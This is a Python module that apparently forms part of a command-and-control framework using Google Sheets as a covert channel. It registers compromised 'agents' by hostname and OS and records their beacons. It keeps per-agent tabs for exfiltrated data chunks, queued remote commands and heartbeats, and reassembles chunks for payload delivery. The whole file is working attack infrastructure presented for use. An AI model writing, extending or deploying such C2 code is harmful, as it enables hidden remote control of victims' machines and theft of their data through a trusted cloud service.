"""
Google Sheets manager with API access helpers
"""
import gspread
from google.oauth2 import service_account
from typing import Optional, List, Dict, Any

from .config import SCOPES, MASTER_COLUMNS, EXFIL_COLUMNS, TASK_COLUMNS, HEARTBEAT_COLUMNS, AGENT_TABS
from .utils import safe_sheet_access


class SheetManager:
    """Base class for Google Sheets operations"""

    def __init__(self, credentials_path: str):
        """Initialize with service account credentials"""
        self.credentials_path = credentials_path
        self.client = None
        self._connect()

    def _connect(self):
        """Establish connection to Google Sheets API"""
        try:
            creds = service_account.Credentials.from_service_account_file(
                self.credentials_path,
                scopes=SCOPES
            )
            self.client = gspread.authorize(creds)
            print(f"[+] Connected to Google Sheets API")
        except Exception as e:
            print(f"[!] Failed to connect to Google Sheets API: {e}")
            raise

    @safe_sheet_access
    def get_sheet(self, sheet_id: str):
        """Get sheet by ID"""
        return self.client.open_by_key(sheet_id)

    @safe_sheet_access
    def create_sheet(self, title: str):
        """Create new Google Sheet"""
        sheet = self.client.create(title)
        return sheet.id

    @safe_sheet_access
    def get_worksheet(self, sheet_id: str, tab_name: str):
        """Get specific worksheet tab"""
        sheet = self.get_sheet(sheet_id)
        try:
            return sheet.worksheet(tab_name)
        except gspread.exceptions.WorksheetNotFound:
            return None

    @safe_sheet_access
    def create_worksheet(self, sheet_id: str, tab_name: str, rows: int = 1000, cols: int = 20):
        """Create new worksheet tab"""
        sheet = self.get_sheet(sheet_id)
        return sheet.add_worksheet(title=tab_name, rows=rows, cols=cols)

    @safe_sheet_access
    def get_all_records(self, sheet_id: str, tab_name: str) -> List[Dict[str, Any]]:
        """Get all records from a worksheet"""
        worksheet = self.get_worksheet(sheet_id, tab_name)
        if not worksheet:
            return []
        return worksheet.get_all_records()

    @safe_sheet_access
    def append_row(self, sheet_id: str, tab_name: str, row_data: List[Any]):
        """Append a row to worksheet"""
        worksheet = self.get_worksheet(sheet_id, tab_name)
        if not worksheet:
            raise ValueError(f"Worksheet {tab_name} not found")
        worksheet.append_row(row_data)

    @safe_sheet_access
    def update_cell(self, sheet_id: str, tab_name: str, row: int, col: int, value: Any):
        """Update a specific cell"""
        worksheet = self.get_worksheet(sheet_id, tab_name)
        if not worksheet:
            raise ValueError(f"Worksheet {tab_name} not found")
        worksheet.update_cell(row, col, value)

    @safe_sheet_access
    def share_sheet(self, sheet_id: str, email: str, role: str = 'writer'):
        """Share sheet with email address"""
        sheet = self.get_sheet(sheet_id)
        sheet.share(email, perm_type='user', role=role)


class MasterSheetManager(SheetManager):
    """Manager for master registration sheet"""

    def __init__(self, credentials_path: str, master_sheet_id: str):
        super().__init__(credentials_path)
        self.master_sheet_id = master_sheet_id
        self._ensure_master_sheet()

    def _ensure_master_sheet(self):
        """Ensure master sheet exists with proper headers"""
        try:
            sheet = self.get_sheet(self.master_sheet_id)
            worksheet = sheet.sheet1

            # Check if headers exist
            first_row = worksheet.row_values(1)
            if not first_row or first_row != MASTER_COLUMNS:
                # Set headers
                worksheet.clear()
                worksheet.append_row(MASTER_COLUMNS)
                print(f"[+] Master sheet headers initialized")
        except Exception as e:
            print(f"[!] Error ensuring master sheet: {e}")
            raise

    def register_agent(self, agent_id: str, sheet_id: str, hostname: str, os_info: str, timestamp: str, status: str = 'active'):
        """Register new agent in master sheet"""
        row_data = [agent_id, sheet_id, hostname, os_info, timestamp, timestamp, status]
        self.append_row(self.master_sheet_id, 'Sheet1', row_data)
        print(f"[+] Agent {agent_id} registered in master sheet")

    def get_all_agents(self) -> List[Dict[str, Any]]:
        """Get all registered agents"""
        return self.get_all_records(self.master_sheet_id, 'Sheet1')

    def update_agent_beacon(self, agent_id: str, timestamp: str):
        """Update last beacon time for an agent"""
        records = self.get_all_agents()
        for idx, record in enumerate(records, start=2):  # Start at 2 (1 is header)
            if record.get('Agent_ID') == agent_id:
                self.update_cell(self.master_sheet_id, 'Sheet1', idx, 6, timestamp)  # Column 6 = Last_Beacon
                break

    def update_agent_status(self, agent_id: str, status: str):
        """Update agent status"""
        records = self.get_all_agents()
        for idx, record in enumerate(records, start=2):
            if record.get('Agent_ID') == agent_id:
                self.update_cell(self.master_sheet_id, 'Sheet1', idx, 7, status)  # Column 7 = Status
                break


class AgentSheetManager(SheetManager):
    """Manager for per-agent sheets"""

    def __init__(self, credentials_path: str, agent_sheet_id: str):
        super().__init__(credentials_path)
        self.agent_sheet_id = agent_sheet_id

    def initialize_agent_sheet(self):
        """Create all necessary tabs with headers"""
        # Create Exfiltration tab
        exfil_ws = self.get_worksheet(self.agent_sheet_id, AGENT_TABS['EXFIL'])
        if not exfil_ws:
            exfil_ws = self.create_worksheet(self.agent_sheet_id, AGENT_TABS['EXFIL'])
        exfil_ws.clear()
        exfil_ws.append_row(EXFIL_COLUMNS)

        # Create Tasks tab
        task_ws = self.get_worksheet(self.agent_sheet_id, AGENT_TABS['TASKS'])
        if not task_ws:
            task_ws = self.create_worksheet(self.agent_sheet_id, AGENT_TABS['TASKS'])
        task_ws.clear()
        task_ws.append_row(TASK_COLUMNS)

        # Create Heartbeat tab
        hb_ws = self.get_worksheet(self.agent_sheet_id, AGENT_TABS['HEARTBEAT'])
        if not hb_ws:
            hb_ws = self.create_worksheet(self.agent_sheet_id, AGENT_TABS['HEARTBEAT'])
        hb_ws.clear()
        hb_ws.append_row(HEARTBEAT_COLUMNS)

        print(f"[+] Agent sheet {self.agent_sheet_id} initialized")

    def write_exfil_chunk(self, timestamp: str, session_id: str, chunk_index: int,
                         total_chunks: int, payload: str, data_type: str):
        """Write exfiltration chunk to sheet"""
        row_data = [timestamp, session_id, chunk_index, total_chunks, payload, data_type]
        self.append_row(self.agent_sheet_id, AGENT_TABS['EXFIL'], row_data)

    def get_exfil_data(self) -> List[Dict[str, Any]]:
        """Get all exfiltration data"""
        return self.get_all_records(self.agent_sheet_id, AGENT_TABS['EXFIL'])

    def get_pending_tasks(self) -> List[Dict[str, Any]]:
        """Get all pending tasks"""
        tasks = self.get_all_records(self.agent_sheet_id, AGENT_TABS['TASKS'])
        return [t for t in tasks if t.get('Status') == 'pending']

    def update_task_status(self, task_id: str, status: str, timestamp: str, result: str = ''):
        """Update task status"""
        tasks = self.get_all_records(self.agent_sheet_id, AGENT_TABS['TASKS'])
        for idx, task in enumerate(tasks, start=2):
            if task.get('Task_ID') == task_id:
                worksheet = self.get_worksheet(self.agent_sheet_id, AGENT_TABS['TASKS'])
                worksheet.update_cell(idx, 4, status)  # Column 4 = Status
                worksheet.update_cell(idx, 6, timestamp)  # Column 6 = Updated
                if result:
                    worksheet.update_cell(idx, 7, result)  # Column 7 = Result
                break

    def create_task(self, task_id: str, command: str, args: str, timestamp: str):
        """Create new task for agent"""
        row_data = [task_id, command, args, 'pending', timestamp, timestamp, '']
        self.append_row(self.agent_sheet_id, AGENT_TABS['TASKS'], row_data)

    def write_heartbeat(self, timestamp: str, status: str, cpu: float, memory: float, network: bool):
        """Write heartbeat data"""
        row_data = [timestamp, status, cpu, memory, network]
        self.append_row(self.agent_sheet_id, AGENT_TABS['HEARTBEAT'], row_data)

    def get_heartbeats(self, limit: int = 10) -> List[Dict[str, Any]]:
        """Get recent heartbeats"""
        heartbeats = self.get_all_records(self.agent_sheet_id, AGENT_TABS['HEARTBEAT'])
        return heartbeats[-limit:] if len(heartbeats) > limit else heartbeats

    def get_data_chunks(self, session_id: str) -> List[Dict[str, Any]]:
        """
        Get all data chunks for a specific session ID
        Used for payload delivery and file reconstruction

        Args:
            session_id: Unique session identifier

        Returns:
            List of chunk dictionaries matching the session_id
        """
        all_data = self.get_exfil_data()
        # Filter chunks for this session
        session_chunks = [chunk for chunk in all_data if chunk.get('Session_ID') == session_id]
        return session_chunks

    def get_all_tasks(self) -> List[Dict[str, Any]]:
        """Get all tasks (not just pending)"""
        return self.get_all_records(self.agent_sheet_id, AGENT_TABS['TASKS'])
